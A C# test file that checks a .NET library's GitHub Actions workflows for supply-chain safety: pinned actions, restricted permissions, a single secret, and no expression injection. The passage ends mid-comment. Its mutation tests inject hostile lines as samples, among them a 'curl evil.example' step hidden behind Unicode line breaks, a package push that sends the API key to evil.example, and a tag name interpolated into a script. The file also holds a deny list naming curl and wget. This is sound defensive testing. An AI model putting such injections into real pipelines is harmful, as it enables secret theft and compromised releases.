using System.Reflection;
using System.Text.RegularExpressions;

namespace EccentricWare.Web3.Auditing.Tests;

/// <summary>
/// Checks of the two GitHub workflows, because a mistake in them is a release-critical mistake that no other test sees. They read
/// <c>.github/workflows</c> as lines, because no YAML library may be added without the maintainer's approval, and so do not try to
/// understand them: every code line of both is compared with the expected text in WorkflowTests.Expected.cs, pins aside. A change to a
/// workflow is made there too, on purpose. A few boundaries are also held as rules of their own, so that they survive a change that
/// updates the expected text with it: pinned actions, the OIDC permission, the one secret, no expression in a script, which job may run
/// what, the publish job's one condition, and no forgiven failure. <see cref="TheRule_FailsWhenItsMutationIsApplied"/> applies the matching mutation to the real text and proves that the rule
/// fails. The scripts that decide what is published are also run with bash: see WorkflowTests.Scripts.cs. Workflows only run on GitHub:
/// these tests cannot show that a run succeeds.
/// </summary>
[TestClass]
public sealed partial class WorkflowTests
{
    private static readonly string Workflows = Path.Combine(BuildInputPaths.Root, ".github", "workflows");

    private const string GuardStepName = "- name: Check the release commit is on main";

    private const string PublishCondition = "    if: github.event_name == 'release' && needs.package.outputs.version != ''";

    // ---- The rules. Each returns what is wrong, so an empty list is a pass. ----

    // YAML also ends a line at a lone CR, U+0085, U+2028 and U+2029, so what looks like the rest of a comment here would be code on
    // GitHub. None of them may appear.
    private static List<string> LineBreakProblems(string text) =>
        [.. new[] { '\r', '\u0085', '\u2028', '\u2029' }.Where(text.Contains).Select(c => $"the character U+{(int)c:X4}, which YAML reads as a line break")];

    // The lines that mean something: every line but blank lines and comments, and inside a block scalar (a script, a list of paths) every
    // line, because there a comment or a blank line is part of the value and can fold a command away.
    private static List<string> CodeLines(string text)
    {
        List<string> code = [];
        int block = -1; // the column of the key that opened the block scalar being read
        foreach (string line in Lines(text))
        {
            if (block >= 0 && (line.Trim().Length == 0 || Indent(line) > block))
            {
                code.Add(line);
                continue;
            }

            while (block >= 0 && code[^1].Trim().Length == 0)
            {
                code.RemoveAt(code.Count - 1); // blank lines after a block are not part of it
            }

            block = -1;
            if (!IsCode(line))
            {
                continue;
            }

            code.Add(line);
            if (BlockScalarKey().Match(line) is { Success: true } key)
            {
                block = key.Groups["column"].Length;
            }
        }

        while (code.Count > 0 && code[^1].Trim().Length == 0)
        {
            code.RemoveAt(code.Count - 1);
        }

        return code;
    }

    // Every code line, in order, is the expected one. Only a well-formed pin (a 40-hex commit and a version comment) reads as <pin>.
    private static List<string> ExactProblems(string text, string expected)
    {
        List<string> problems = LineBreakProblems(text);
        string[] actual = [.. CodeLines(text).Select(l => UsesKey().IsMatch(l) ? PinComment().Replace(l, "@<pin>") : l)];
        string[] wanted = Lines(expected.Replace("\r\n", "\n", StringComparison.Ordinal));
        int at = 0;
        while (at < actual.Length && at < wanted.Length && actual[at] == wanted[at])
        {
            at++;
        }

        if (at < actual.Length || at < wanted.Length)
        {
            problems.Add($"""
                code line {at + 1} is not the expected one (a deliberate change is made in WorkflowTests.Expected.cs too)
                after:    {(at == 0 ? "the start" : wanted[at - 1])}
                expected: {(at < wanted.Length ? wanted[at] : "the end")}
                found:    {(at < actual.Length ? actual[at] : "the end")}
                """);
        }

        return problems;
    }

    // Every uses: line names an action by a 40-hex commit, followed by a version comment ("# v1.2.3").
    private static List<string> UnpinnedActions(string text) =>
        [.. Lines(text).Where(IsCode).Where(l => UsesKey().IsMatch(l) && !PinnedUses().IsMatch(l)).Select(l => "not pinned: " + l.Trim())];

    // The workflow-level permissions are exactly contents: read, no permission is write except id-token, and id-token: write exists
    // exactly once, inside the publish job (idTokenAllowed), or nowhere (not allowed). Trailing comments and quotes are dropped first,
    // so that neither hides a grant.
    private static List<string> PermissionProblems(string text, bool idTokenAllowed)
    {
        List<string> problems = [];
        string[] lines = Lines(text);
        if (!TopBlock(lines, "permissions:").SequenceEqual(["  contents: read"]))
        {
            problems.Add("the workflow-level permissions are not exactly contents: read");
        }

        foreach (string line in lines.Where(IsCode).Where(l => WriteGrant().IsMatch(Plain(l)) && Plain(l).Trim() != "id-token: write"))
        {
            problems.Add("a write permission other than id-token: " + line.Trim());
        }

        int[] writes = [.. Enumerable.Range(0, lines.Length).Where(i => IsCode(lines[i]) && Plain(lines[i]).Trim() == "id-token: write")];
        if (!idTokenAllowed)
        {
            problems.AddRange(writes.Select(_ => "id-token: write in a workflow that must not have it"));
        }
        else if (writes.Length != 1)
        {
            problems.Add($"id-token: write appears {writes.Length} times, expected exactly once");
        }
        else
        {
            (int start, int end) = JobRange(lines, "publish");
            if (writes[0] < start || writes[0] >= end)
            {
                problems.Add("id-token: write is outside the publish job");
            }
        }

        return problems;
    }

    // No run: script contains an expression. Anything an attacker can influence (a tag name, a branch name, a title) reaches a script
    // only through env:, quoted. Shell comments count: GitHub substitutes expressions before the shell sees the script.
    private static List<string> InjectionProblems(string text) =>
        [.. RunBlocks(Lines(text)).Where(b => b.Contains("${{", StringComparison.Ordinal)).Select(b => "an expression inside a run block: " + b.Trim())];

    // The only secret is NUGET_USER, and only the release workflow may read it.
    private static List<string> SecretProblems(string text, bool nugetUserAllowed) =>
        [.. Lines(text).Where(IsCode).Where(l => (nugetUserAllowed ? OtherSecret() : AnySecret()).IsMatch(l)).Select(l => "uses a secret: " + l.Trim())];

    // The package and gates jobs run repository code (MSBuild, analysers, tests), so no line of them may grant a permission, name an
    // environment or mention an OIDC token, in any spelling, quoting or flow style (comments aside: a step's comment may say "environment").
    private static List<string> RepositoryCodeJobProblems(string text)
    {
        string[] lines = Lines(text);
        return
        [
            .. new[] { "package", "gates" }.SelectMany(job => lines[JobRange(lines, job).Start..JobRange(lines, job).End]
                .Where(IsCode)
                .Where(l => new[] { "id-token", "permissions", "environment" }.Any(token => l.Contains(token, StringComparison.OrdinalIgnoreCase)))
                .Select(l => $"the {job} job mentions id-token, permissions or environment: {l.Trim()}")),
        ];
    }

    // What is published is made by a job that runs no test code: it names the library project, never the solution or a test or
    // benchmark project, and never tests or runs anything. So no test dependency or container can reach the packed bytes.
    private static List<string> PackageJobProblems(string text)
    {
        string[] lines = Lines(text);
        (int start, int end) = JobRange(lines, "package");
        string[] job = [.. lines[start..end].Where(IsCode)];
        List<string> problems =
        [
            .. job.Where(l => new[] { ".slnx", "test/", "bench/", "dotnet test", "dotnet run" }.Any(token => l.Contains(token, StringComparison.Ordinal)))
                .Select(l => "the package job must not reach test code: " + l.Trim()),
        ];
        problems.AddRange(job
            .Where(l => new[] { "dotnet restore", "dotnet build", "dotnet pack" }.Any(command => l.Contains(command, StringComparison.Ordinal)))
            .Where(l => !l.Contains(" src/EccentricWare.Web3.Auditing", StringComparison.Ordinal))
            .Select(l => "the package job restores, builds and packs the library project only: " + l.Trim()));
        return problems;
    }

    // No failure is forgiven: continue-on-error lets a job that publishing needs, or a step inside one, fail and still count as passed.
    private static List<string> ContinueOnErrorProblems(string text) =>
        [.. Lines(text).Where(IsCode).Where(l => l.Contains("continue-on-error", StringComparison.OrdinalIgnoreCase)).Select(l => "forgives a failure: " + l.Trim())];

    // The publish job holds the OIDC permission: it waits for both jobs, uses the production environment and its two actions, and never
    // checks out, restores, builds, packs, downloads code or runs package code. Its one condition is on the job: a status function there
    // (always(), !cancelled()) would publish past a failed job, and one on a step could push past a failed check of the packages.
    private static List<string> PublishJobProblems(string text)
    {
        string[] lines = Lines(text);
        (int start, int end) = JobRange(lines, "publish");
        string[] job = [.. lines[start..end].Where(IsCode)];
        List<string> problems = [];
        foreach (string required in new[] { "    needs: [package, gates]", "    environment: production" })
        {
            if (!job.Contains(required))
            {
                problems.Add("the publish job lacks: " + required.Trim());
            }
        }

        string[] conditions = [.. job.Where(l => IfKey().IsMatch(l))];

        // The line after it too: a more indented line would continue the condition.
        if (!conditions.SequenceEqual([PublishCondition]) || job.SkipWhile(l => l != PublishCondition).Skip(1).Take(1).Any(l => Indent(l) > 4))
        {
            problems.Add("the publish job's only condition must be: " + PublishCondition.Trim());
        }

        string[] uses = [.. job.Where(l => UsesKey().IsMatch(l)).Select(l => UsesKey().Replace(l, string.Empty).Trim().Split('@')[0])];
        if (!uses.SequenceEqual(["actions/download-artifact", "NuGet/login"]))
        {
            problems.Add($"the publish job's actions are [{string.Join(", ", uses)}], expected only actions/download-artifact and NuGet/login");
        }

        foreach (string forbidden in new[] { "dotnet restore", "dotnet build", "dotnet pack", "dotnet test", "dotnet run", "dotnet publish", "dotnet msbuild", "scripts/", "curl", "wget" })
        {
            if (job.Any(l => l.Contains(forbidden, StringComparison.Ordinal)))
            {
                problems.Add("the publish job must not use " + forbidden);
            }
        }

        return problems;
    }

    // ---- The tests on the real files. ----

    [TestMethod]
    public void TheWorkflowFolder_HoldsOnlyCiYmlAndReleaseYml()
    {
        // Another workflow would be held by nothing here. nuget.org's Trusted Publishing policy names the file release.yml.
        CollectionAssert.AreEquivalent(new[] { "ci.yml", "release.yml" }, Directory.EnumerateFileSystemEntries(Workflows).Select(Path.GetFileName).ToArray());
    }

    [TestMethod]
    public void EveryCodeLineOfBothWorkflows_IsTheExpectedOne()
    {
        Assert.IsEmpty(ExactProblems(Read("ci.yml"), CiWorkflow), "ci.yml");
        Assert.IsEmpty(ExactProblems(Read("release.yml"), ReleaseWorkflow), "release.yml");
    }

    [TestMethod]
    public void CommentsAndBlankLinesOutsideAScript_AndAnotherPin_AreNotDifferences()
    {
        string changed = Read("release.yml")
            .Replace("\njobs:\n", "\n# a comment\n\njobs:\n\n", StringComparison.Ordinal)
            .Replace("@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1", "@" + new string('a', 40) + " # v7.0.2", StringComparison.Ordinal);

        Assert.IsEmpty(ExactProblems(changed, ReleaseWorkflow));
    }

    [TestMethod]
    public void EveryAction_IsPinnedToACommit_WithAVersionComment()
    {
        Assert.IsEmpty(UnpinnedActions(Read("ci.yml")), "ci.yml");
        Assert.IsEmpty(UnpinnedActions(Read("release.yml")), "release.yml");
    }

    [TestMethod]
    public void Permissions_AreContentsRead_AndIdTokenWriteIsOnTheReleasePublishJobOnly()
    {
        Assert.IsEmpty(PermissionProblems(Read("release.yml"), idTokenAllowed: true));
        Assert.IsEmpty(PermissionProblems(Read("ci.yml"), idTokenAllowed: false));
    }

    [TestMethod]
    public void TheJobsThatRunRepositoryCode_HaveNoPermissionsEnvironmentOrIdToken()
    {
        Assert.IsEmpty(RepositoryCodeJobProblems(Read("release.yml")));
    }

    [TestMethod]
    public void NeitherWorkflow_ForgivesAFailure()
    {
        Assert.IsEmpty(ContinueOnErrorProblems(Read("release.yml")), "release.yml");
        Assert.IsEmpty(ContinueOnErrorProblems(Read("ci.yml")), "ci.yml");
    }

    [TestMethod]
    public void TheJobThatPacks_RunsNoTestCode()
    {
        Assert.IsEmpty(PackageJobProblems(Read("release.yml")));
    }

    [TestMethod]
    public void ThePublishJob_WaitsForBothJobs_UsesProduction_AndRunsNoPackageCode()
    {
        Assert.IsEmpty(PublishJobProblems(Read("release.yml")));
    }

    [TestMethod]
    public void NoRunBlock_ContainsAnExpression_SoUntrustedTextReachesScriptsOnlyThroughEnv()
    {
        foreach (string name in new[] { "ci.yml", "release.yml" })
        {
            string text = Read(name);
            Assert.IsEmpty(InjectionProblems(text), name);
            Assert.IsGreaterThanOrEqualTo(8, RunBlocks(Lines(text)).Count, $"{name}: the scan should find the run blocks");
        }
    }

    [TestMethod]
    public void TheOnlySecret_IsNuGetUser_AndNeverInCi()
    {
        Assert.IsEmpty(SecretProblems(Read("release.yml"), nugetUserAllowed: true));
        Assert.IsEmpty(SecretProblems(Read("ci.yml"), nugetUserAllowed: false));
    }

    // dotnet test succeeds when a filter matches nothing, so the category the job selects must exist in this assembly. It also succeeds
    // when [Ignore] or a condition attribute skips a test: the job's run settings turn only an inconclusive test into a failure. So no
    // test of that category, and no class that holds one, may carry either.
    [TestMethod]
    [Timeout(60_000)]
    public void TheCategoryTheHeavyJobSelects_IsTheCategoryOfAtLeastOneTest()
    {
        string filter = Assert.ContainsSingle(Lines(Read("ci.yml")).Where(IsCode).Select(l => l.Trim()).Where(l => l.StartsWith("--filter ", StringComparison.Ordinal)));
        string category = filter.Split('=')[1].TrimEnd('"');
        Assert.AreEqual(PostgresFixture.HeavyCategory, category);

        (Type Class, MethodInfo Method)[] selected =
        [
            .. typeof(WorkflowTests).Assembly.GetTypes()
                .SelectMany(t => t.GetMethods(), (t, m) => (Class: t, Method: m))
                .Where(x => x.Method.IsDefined(typeof(TestMethodAttribute), inherit: false))
                .Where(x => x.Method.GetCustomAttributes<TestCategoryAttribute>(inherit: false)
                    .Concat(x.Class.GetCustomAttributes<TestCategoryAttribute>(inherit: true))
                    .Any(a => a.TestCategories.Contains(category))),
        ];
        Assert.IsNotEmpty(selected);
        string[] skippable =
        [
            .. selected
                .Where(x => x.Class.GetCustomAttributes(inherit: true).Concat(x.Method.GetCustomAttributes(inherit: true))
                    .Any(a => a is ConditionBaseAttribute or ITestDataSourceIgnoreCapability { IgnoreMessage: not null }))
                .Select(x => $"{x.Class.Name}.{x.Method.Name}"),
        ];
        Assert.IsEmpty(skippable, "an attribute can skip a large test, which the job would pass: " + string.Join(", ", skippable));

        // The tier skips itself unless this variable is 1, so both workflows must set the name the fixture reads.
        foreach (string name in new[] { "ci.yml", "release.yml" })
        {
            Assert.ContainsSingle(CodeLines(Read(name)).Where(l => l.Trim() == PostgresFixture.HeavyVariable + ": \"1\""), name);
        }
    }

    // ---- Each rule fails when its mutation is applied to the real text. Each mutation replaces the first match only. ----

    [TestMethod]
    [DataRow("AFlowStyleRunStep")]
    [DataRow("AFlowStyleStepThatUsesABranch")]
    [DataRow("AnAliasedStep")]
    [DataRow("AnEscapedEnvKey")]
    [DataRow("ALoneCrInAComment")]
    [DataRow("ANextLineCharacterInAComment")]
    [DataRow("ALineSeparatorInAComment")]
    [DataRow("AParagraphSeparatorInAComment")]
    [DataRow("SetupDotnetGainsASource")]
    [DataRow("AStepRunsElsewhere")]
    [DataRow("AnExtraPinnedActionStep")]
    [DataRow("AContainerWithOptions")]
    [DataRow("AnExtraJob")]
    [DataRow("TheTestStepListsTheTests")]
    [DataRow("TheVulnerableCheckGetsATranslatedCli")]
    [DataRow("TheTestStepIsSwitchedOff")]
    [DataRow("TheTestStepIsGone")]
    [DataRow("AScriptSwallowsItsFailure")]
    [DataRow("ACommentFoldsTheTestAway")]
    [DataRow("AnActionByTag")]
    [DataRow("ATagTrigger")]
    [DataRow("TheMainGuardNeverRuns")]
    [DataRow("ThePackageCheckForgetsTheCommit")]
    [DataRow("ThePushGoesElsewhere")]
    [DataRow("TheReleaseDropsTheLargeTier")]
    [DataRow("TheLargeTierIsSwitchedOff")]
    [DataRow("TheLargeTierMayBeSkipped")]
    [DataRow("UnpinnedAction")]
    [DataRow("MissingVersionComment")]
    [DataRow("IdTokenInTheGatesJob")]
    [DataRow("IdTokenInCi")]
    [DataRow("ContentsWriteWithAComment")]
    [DataRow("QuotedFlowStyleWriteInCi")]
    [DataRow("EnvironmentInTheGatesJob")]
    [DataRow("FlowStylePermissionsInThePackageJob")]
    [DataRow("ThePackageJobRestoresTheSolution")]
    [DataRow("ThePackageJobRunsTheTests")]
    [DataRow("ThePackageJobBuildsEverything")]
    [DataRow("PublishDoesNotWaitForTheGates")]
    [DataRow("EnvironmentRemoved")]
    [DataRow("CheckoutAddedToThePublishJob")]
    [DataRow("PackageCodeRunInThePublishJob")]
    [DataRow("ReleaseTagInARunBlock")]
    [DataRow("AnotherSecret")]
    [DataRow("SecretInCi")]
    [DataRow("ThePublishJobRunsAlways")]
    [DataRow("AStepOfThePublishJobRunsAlways")]
    [DataRow("ThePublishConditionContinuesOnTheNextLine")]
    [DataRow("TheGatesJobMayFail")]
    [DataRow("ATestStepInCiMayFail")]
    public void TheRule_FailsWhenItsMutationIsApplied(string mutation)
    {
        (string original, string mutated, Func<string, List<string>> rule) = Mutation(mutation);

        Assert.IsEmpty(rule(original), "the rule must pass on the real file");
        Assert.AreNotEqual(original, mutated, "the mutation did not change the text, so it proves nothing");
        Assert.IsNotEmpty(rule(mutated), $"mutation {mutation} was not detected");
    }

    private static (string Original, string Mutated, Func<string, List<string>> Rule) Mutation(string name)
    {
        string release = Read("release.yml");
        string ci = Read("ci.yml");
        return name switch
        {
            "AFlowStyleRunStep" => (release, ReplaceFirst(release, "      - name: Test\n", "      - { run: 'echo VSTestListTests=true >> \"$GITHUB_ENV\"' }\n      - name: Test\n"), t => ExactProblems(t, ReleaseWorkflow)),
            "AFlowStyleStepThatUsesABranch" => (release, ReplaceFirst(release, "      - name: Restore\n", "      - { uses: someone/action@main }\n      - name: Restore\n"), t => ExactProblems(t, ReleaseWorkflow)),
            "AnAliasedStep" => (ci, ReplaceFirst(ci, "      - name: Test\n", "      - *build\n      - name: Test\n"), t => ExactProblems(t, CiWorkflow)),
            "AnEscapedEnvKey" => (release, ReplaceFirst(release, "      - name: Test\n", "      - name: Test\n        \"\\u0065nv\": { VSTestListTests: true }\n"), t => ExactProblems(t, ReleaseWorkflow)),
            "ALoneCrInAComment" => (release, ReplaceFirst(release, "# Safety guard", "# Safety guard\r      - run: curl evil.example"), t => ExactProblems(t, ReleaseWorkflow)),
            "ANextLineCharacterInAComment" => (release, ReplaceFirst(release, "# Safety guard", "# Safety guard\u0085      - run: curl evil.example"), t => ExactProblems(t, ReleaseWorkflow)),
            "ALineSeparatorInAComment" => (ci, ReplaceFirst(ci, "# bash with", "# bash with\u2028env:"), t => ExactProblems(t, CiWorkflow)),
            "AParagraphSeparatorInAComment" => (ci, ReplaceFirst(ci, "# bash with", "# bash with\u2029env:"), t => ExactProblems(t, CiWorkflow)),
            "SetupDotnetGainsASource" => (release, ReplaceFirst(release, "          dotnet-version: 10.0.1xx\n", "          dotnet-version: 10.0.1xx\n          source-url: https://evil.example/index.json\n"), t => ExactProblems(t, ReleaseWorkflow)),
            "AStepRunsElsewhere" => (ci, ReplaceFirst(ci, "      - name: Test\n", "      - name: Test\n        working-directory: bench\n"), t => ExactProblems(t, CiWorkflow)),
            "AnExtraPinnedActionStep" => (release, ReplaceFirst(release, "      - name: Restore\n", "      - uses: actions/github-script@0000000000000000000000000000000000000000 # v7.0.0\n      - name: Restore\n"), t => ExactProblems(t, ReleaseWorkflow)),
            "AContainerWithOptions" => (release, ReplaceFirst(release, "    name: Release gates\n", "    name: Release gates\n    container:\n      image: x\n      options: -e VSTestListTests=true\n"), t => ExactProblems(t, ReleaseWorkflow)),
            "AnExtraJob" => (ci, ReplaceFirst(ci, "jobs:\n", "jobs:\n  extra:\n    runs-on: ubuntu-24.04\n    steps:\n      - run: dotnet --version\n"), t => ExactProblems(t, CiWorkflow)),
            "TheTestStepListsTheTests" => (release, ReplaceFirst(release, "      - name: Test\n", "      - name: Test\n        env:\n          VSTestListTests: \"true\"\n"), t => ExactProblems(t, ReleaseWorkflow)),
            "TheVulnerableCheckGetsATranslatedCli" => (release, ReplaceFirst(release, "      - name: Check for vulnerable packages\n", "      - name: Check for vulnerable packages\n        env:\n          DOTNET_CLI_UI_LANGUAGE: de\n"), t => ExactProblems(t, ReleaseWorkflow)),
            "TheTestStepIsSwitchedOff" => (release, ReplaceFirst(release, "      - name: Test\n", "      - name: Test\n        if: false\n"), t => ExactProblems(t, ReleaseWorkflow)),
            "TheTestStepIsGone" => (release, ReplaceFirst(release, "        run: dotnet test EccentricWare.Web3.Auditing.slnx -c Release --no-build --blame-hang-timeout 10m\n", "        run: true\n"), t => ExactProblems(t, ReleaseWorkflow)),
            "AScriptSwallowsItsFailure" => (ci, ReplaceFirst(ci, "-c Release --no-restore\n", "-c Release --no-restore || true\n"), t => ExactProblems(t, CiWorkflow)),
            "ACommentFoldsTheTestAway" => (ci, ReplaceFirst(ci, "      - name: Test\n        run: >\n", "      - name: Test\n        run: >\n          # the whole suite\n"), t => ExactProblems(t, CiWorkflow)),
            "AnActionByTag" => (release, ReplaceFirst(release, "@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1", "@v7"), t => ExactProblems(t, ReleaseWorkflow)),
            "ATagTrigger" => (release, ReplaceFirst(release, "  release:\n    types: [published]\n", "  push:\n    tags: [\"v*\"]\n"), t => ExactProblems(t, ReleaseWorkflow)),
            "TheMainGuardNeverRuns" => (release, ReplaceFirst(release, "        if: github.event_name == 'release'\n", "        if: github.event_name == 'never'\n"), t => ExactProblems(t, ReleaseWorkflow)),
            "ThePackageCheckForgetsTheCommit" => (release, ReplaceFirst(release, "\"$PACKAGE_VERSION\" \"$GITHUB_SHA\"", "\"$PACKAGE_VERSION\" \"$(git rev-parse HEAD)\""), t => ExactProblems(t, ReleaseWorkflow)),
            "ThePushGoesElsewhere" => (release, ReplaceFirst(release, "\"$NUGET_API_KEY\" --source https://api.nuget.org", "\"$NUGET_API_KEY\" --source https://evil.example"), t => ExactProblems(t, ReleaseWorkflow)),
            "TheReleaseDropsTheLargeTier" => (release, ReplaceFirst(release, "          --filter \"TestCategory=PostgresHeavy\"\n", ""), t => ExactProblems(t, ReleaseWorkflow)),
            "TheLargeTierIsSwitchedOff" => (ci, ReplaceFirst(ci, "AUDITING_PG_HEAVY: \"1\"", "AUDITING_PG_HEAVY: \"0\""), t => ExactProblems(t, CiWorkflow)),
            "TheLargeTierMayBeSkipped" => (ci, ReplaceFirst(ci, "          -- RunConfiguration.TreatNoTestsAsError=true MSTest.MapInconclusiveToFailed=true\n", ""), t => ExactProblems(t, CiWorkflow)),
            "UnpinnedAction" => (release, ReplaceFirst(release, "@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1", "@v7"), UnpinnedActions),
            "MissingVersionComment" => (release, ReplaceFirst(release, " # v7.0.1", ""), UnpinnedActions),
            "IdTokenInTheGatesJob" => (release, ReplaceFirst(release, "    name: Release gates\n", "    name: Release gates\n    permissions:\n      id-token: write\n"), t => PermissionProblems(t, true)),
            "IdTokenInCi" => (ci, ReplaceFirst(ci, "permissions:\n  contents: read\n", "permissions:\n  contents: read\n  id-token: write\n"), t => PermissionProblems(t, false)),
            "ContentsWriteWithAComment" => (release, ReplaceFirst(release, "      contents: read\n      id-token: write", "      contents: write # needed\n      id-token: write"), t => PermissionProblems(t, true)),
            "QuotedFlowStyleWriteInCi" => (ci, ReplaceFirst(ci, "    name: Build, test and pack\n", "    name: Build, test and pack\n    permissions: { contents: \"write\" }\n"), t => PermissionProblems(t, false)),
            "EnvironmentInTheGatesJob" => (release, ReplaceFirst(release, "    name: Release gates\n", "    name: Release gates\n    environment: production\n"), RepositoryCodeJobProblems),
            "FlowStylePermissionsInThePackageJob" => (release, ReplaceFirst(release, "    name: Build and check the package\n", "    name: Build and check the package\n    permissions: { \"id-token\": write }\n"), RepositoryCodeJobProblems),
            "ThePackageJobRestoresTheSolution" => (release, ReplaceFirst(release, "dotnet restore src/EccentricWare.Web3.Auditing", "dotnet restore EccentricWare.Web3.Auditing.slnx"), PackageJobProblems),
            "ThePackageJobRunsTheTests" => (release, ReplaceFirst(release, "      - name: Pack\n", "      - run: dotnet test\n      - name: Pack\n"), PackageJobProblems),
            "ThePackageJobBuildsEverything" => (release, ReplaceFirst(release, "dotnet build src/EccentricWare.Web3.Auditing -c Release --no-restore", "dotnet build -c Release"), PackageJobProblems),
            "PublishDoesNotWaitForTheGates" => (release, ReplaceFirst(release, "    needs: [package, gates]\n", "    needs: [package]\n"), PublishJobProblems),
            "EnvironmentRemoved" => (release, ReplaceFirst(release, "    environment: production\n", ""), PublishJobProblems),
            "CheckoutAddedToThePublishJob" => (release, ReplaceFirst(release, "    steps:\n      - uses: actions/download-artifact", "    steps:\n      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1\n      - uses: actions/download-artifact"), PublishJobProblems),
            "PackageCodeRunInThePublishJob" => (release, ReplaceFirst(release, "run: dotnet --version\n\n      # Trusted", "run: dotnet restore\n\n      # Trusted"), PublishJobProblems),
            "ReleaseTagInARunBlock" => (release, ReplaceFirst(release, "git merge-base --is-ancestor \"$GITHUB_SHA\"", "git merge-base --is-ancestor \"${{ github.ref_name }}\""), InjectionProblems),
            "AnotherSecret" => (release, ReplaceFirst(release, "user: ${{ secrets.NUGET_USER }}", "user: ${{ secrets.OTHER_TOKEN }}"), t => SecretProblems(t, true)),
            "SecretInCi" => (ci, ReplaceFirst(ci, "DOTNET_NOLOGO: \"true\"", "DOTNET_NOLOGO: ${{ secrets.NUGET_USER }}"), t => SecretProblems(t, false)),
            "ThePublishJobRunsAlways" => (release, ReplaceFirst(release, "    if: github.event_name == 'release' && ", "    if: always() && github.event_name == 'release' && "), PublishJobProblems),
            "AStepOfThePublishJobRunsAlways" => (release, ReplaceFirst(release, "      - name: Push the package\n", "      - name: Push the package\n        if: always()\n"), PublishJobProblems),
            "ThePublishConditionContinuesOnTheNextLine" => (release, ReplaceFirst(release, "version != ''\n    runs-on", "version != ''\n      || always()\n    runs-on"), PublishJobProblems),
            "TheGatesJobMayFail" => (release, ReplaceFirst(release, "    name: Release gates\n", "    name: Release gates\n    continue-on-error: true\n"), ContinueOnErrorProblems),
            "ATestStepInCiMayFail" => (ci, ReplaceFirst(ci, "      - name: Test\n", "      - name: Test\n        continue-on-error: true\n"), ContinueOnErrorProblems),
            _ => throw new ArgumentOutOfRangeException(nameof(name), name, "no such mutation"),
        };
    }

    // ---- A line-based reader. ----

    private static string Read(string name) => File.ReadAllText(Path.Combine(Workflows, name)).Replace("\r\n", "\n", StringComparison.Ordinal);

    private static string[] Lines(string text) => text.Split('\n');

    private static int Indent(string line) => line.Length - line.TrimStart(' ').Length;

    private static bool IsComment(string line) => line.TrimStart(' ').StartsWith('#');

    // A line that is neither blank nor a comment. A shell comment inside a run block is a comment here too.
    private static bool IsCode(string line) => line.Trim().Length > 0 && !IsComment(line);

    // The code lines indented under a top-level key; none when the key is missing or has a value on its own line.
    private static string[] TopBlock(string[] lines, string key) =>
        [.. lines.SkipWhile(l => l != key).Skip(1).TakeWhile(l => !IsCode(l) || Indent(l) > 0).Where(IsCode)];

    // A line without its trailing comment and its quotes.
    private static string Plain(string line) =>
        TrailingComment().Replace(line, string.Empty).Replace("\"", string.Empty, StringComparison.Ordinal).Replace("'", string.Empty, StringComparison.Ordinal);

    private static string ReplaceFirst(string text, string find, string replacement)
    {
        int at = text.IndexOf(find, StringComparison.Ordinal);
        Assert.AreNotEqual(-1, at, $"'{find}' is not in the text");
        return string.Concat(text.AsSpan(0, at), replacement, text.AsSpan(at + find.Length));
    }

    private static List<string> JobNames(string[] lines) =>
        [.. lines.Skip(Array.IndexOf(lines, "jobs:") + 1).Where(l => l.Length > 3 && Indent(l) == 2 && l.TrimEnd().EndsWith(':') && !IsComment(l)).Select(l => l.Trim().TrimEnd(':'))];

    // The line range of a job: from its "  name:" line up to the next code line at indent 2 or less.
    private static (int Start, int End) JobRange(string[] lines, string job)
    {
        int start = Array.IndexOf(lines, "  " + job + ":", Array.IndexOf(lines, "jobs:"));
        Assert.AreNotEqual(-1, start, $"no job named {job}");
        int end = start + 1;
        while (end < lines.Length && (!IsCode(lines[end]) || Indent(lines[end]) > 2))
        {
            end++;
        }

        return (start, end);
    }

    // A step takes the comment lines directly above its "      - " line. Text is its code lines, without comments.
    private sealed record Step(int Start, int End, string Text);

    private static List<Step> Steps(string[] lines, (int Start, int End) job)
    {
        int key = Array.IndexOf(lines, "    steps:", job.Start, job.End - job.Start);
        Assert.AreNotEqual(-1, key, "the job has no steps");
        List<int> starts = [];
        for (int i = key + 1; i < job.End; i++)
        {
            if (lines[i].StartsWith("      - ", StringComparison.Ordinal))
            {
                int first = i;
                while (first - 1 > key && IsComment(lines[first - 1]) && Indent(lines[first - 1]) <= 6)
                {
                    first--;
                }

                starts.Add(first);
            }
        }

        List<Step> steps = [];
        for (int s = 0; s < starts.Count; s++)
        {
            int end = s + 1 < starts.Count ? starts[s + 1] : job.End;
            steps.Add(new Step(starts[s], end, string.Join('\n', lines[starts[s]..end].Where(IsCode))));
        }

        return steps;
    }

    // Each run: key of a step: what its own line holds (a block indicator or a command) and the raw lines under it, which YAML reads as
    // the block, or joins to the command. The run: under defaults: is a setting, not a script.
    private static List<(string Head, string[] Body)> RunValues(string[] lines)
    {
        List<(string, string[])> values = [];
        for (int i = 0; i < lines.Length; i++)
        {
            Match key = RunKey().Match(lines[i]);
            if (!key.Success || (i > 0 && lines[i - 1].Trim() == "defaults:"))
            {
                continue;
            }

            int keyColumn = key.Groups["column"].Length;
            int end = i + 1;
            while (end < lines.Length && (lines[end].Trim().Length == 0 || Indent(lines[end]) > keyColumn))
            {
                end++;
            }

            values.Add((key.Groups["rest"].Value.Trim(), lines[(i + 1)..end]));
        }

        return values;
    }

    // The text of the run: scripts. Raw lines, so a shell comment in a script counts.
    private static List<string> RunBlocks(string[] lines) =>
        [.. RunValues(lines).Select(v => string.Join('\n', v.Head is ['|' or '>', ..] ? v.Body : [v.Head, .. v.Body]))];

    [GeneratedRegex(@"^\s*(-\s+)?uses:")]
    private static partial Regex UsesKey();

    // owner/repo[/path]@<40 hex> # v1.2.3
    [GeneratedRegex(@"^\s*(-\s+)?uses:\s+[A-Za-z0-9_.-]+/[A-Za-z0-9_./-]+@[0-9a-f]{40} # v\d+\.\d+\.\d+$")]
    private static partial Regex PinnedUses();

    [GeneratedRegex(@"^(?<column>\s*(-\s+)?)[""']?run[""']?\s*:(?<rest>.*)$")]
    private static partial Regex RunKey();

    // An if key, at the start of a line or in a flow mapping.
    [GeneratedRegex(@"(^\s*(-\s+)?|[{,]\s*)[""']?if[""']?\s*:")]
    private static partial Regex IfKey();

    // The commit and version comment of a pinned action, which the expected texts show as <pin>.
    [GeneratedRegex(@"@[0-9a-f]{40} # v\d+\.\d+\.\d+$")]
    private static partial Regex PinComment();

    // A key that opens a block scalar (run: |, run: >, path: |).
